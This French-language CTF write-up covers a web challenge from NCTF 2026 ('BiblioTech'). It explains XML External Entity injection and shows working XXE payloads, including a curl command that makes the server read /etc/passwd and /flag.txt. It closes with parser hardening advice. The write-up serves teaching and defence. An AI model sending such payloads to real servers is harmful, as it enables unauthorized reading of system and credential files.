---
title: "NCTF 2026 : BiblioTech (XXE)"
description: "Une application de bibliothèque qui accepte du XML : lire des fichiers du serveur avec une XXE."
date: 2026-11-30 09:30:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (XXE) |
| **Flag** | `NCTF{...}` (propre à l'instance) |
| **Résolu par** | **5KY11D01** |

---

![BiblioTech : aperçu](/assets/img/posts/nctf/nctf-bibliotech-01-brief.svg){: .shadow .rounded-10 }


### Write-up de BiblioTech

**BiblioTech** est une application de bibliothèque qui accepte des données au format **XML** (import de fiches, recherche, etc.). Dès qu'un serveur **parse du XML fourni par l'utilisateur** sans désactiver les entités externes, on peut l'obliger à lire des fichiers locaux. C'est une faille **XML External Entity (XXE)**.

#### C'est quoi une entité XML ?

Le XML permet de définir des « variables » appelées **entités**. Une entité *externe* peut pointer vers une URL ou un **fichier du serveur** :

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

Quand le parseur rencontre `&xxe;`, il **remplace** par le contenu de `/etc/passwd`. Si l'application réaffiche ensuite ce champ, le fichier fuite dans la réponse.

#### Reconnaissance

1. Repérer un endpoint qui reçoit du XML (un en-tête `Content-Type: application/xml`, ou un champ où l'on colle du XML).
2. Envoyer un XML normal et vérifier qu'un champ est **renvoyé tel quel** dans la réponse : c'est ce champ qui servira à exfiltrer.

#### Exploitation

```bash
curl -s https://<instance>/<endpoint> \
  -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<data><title>&xxe;</title></data>'
```

Le champ `title` revient avec le contenu de `/flag.txt`. Si on ne connaît pas le chemin du flag, on lit d'abord `file:///etc/passwd` (ce qui prouve l'XXE), puis on teste des chemins classiques : `/flag`, `/flag.txt`, `/app/flag.txt`, `/home/*/flag`.

> Variante utile si le flag n'apparaît pas directement (XXE « aveugle ») : exfiltration **out-of-band** via une DTD externe qui envoie le contenu à un serveur qu'on contrôle. Ici la version directe suffisait.
{: .prompt-tip }

#### La logique derrière le challenge

Le but pédagogique est de montrer que **« parser du XML » n'est pas une opération anodine**. Les parseurs XML historiques activent par défaut la résolution des entités externes (une fonctionnalité des années 2000 pour la modularité des documents). L'auteur te met donc devant un formulaire qui a l'air inoffensif, mais dont le moteur sous-jacent obéit aveuglément à `SYSTEM "file://..."`. Comprendre l'XXE, c'est comprendre que la confiance accordée au **format** d'entrée (et pas seulement à son contenu) peut ouvrir une lecture arbitraire de fichiers, voire du SSRF.

#### Comment corriger

Désactiver explicitement les entités externes et les DOCTYPE dans le parseur. En Python avec `lxml` : `etree.XMLParser(resolve_entities=False, no_network=True, load_dtd=False)` ; mieux encore, utiliser `defusedxml`, qui bloque XXE et billion-laughs par défaut. En Java, mettre `FEATURE_SECURE_PROCESSING` et `disallow-doctype-decl` à `true`. Règle générale : **interdire les DTD** quand le document vient de l'extérieur, et n'accepter que le schéma strictement attendu.


![BiblioTech : exécution](/assets/img/posts/nctf/nctf-bibliotech-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
